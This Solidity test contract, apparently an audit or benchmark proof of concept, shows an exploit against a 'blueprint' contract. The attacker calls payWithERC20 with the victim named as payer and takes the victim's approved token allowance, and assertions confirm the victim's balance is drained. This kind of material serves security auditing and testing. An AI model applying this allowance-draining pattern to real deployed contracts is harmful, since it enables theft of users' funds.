// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
    }
}
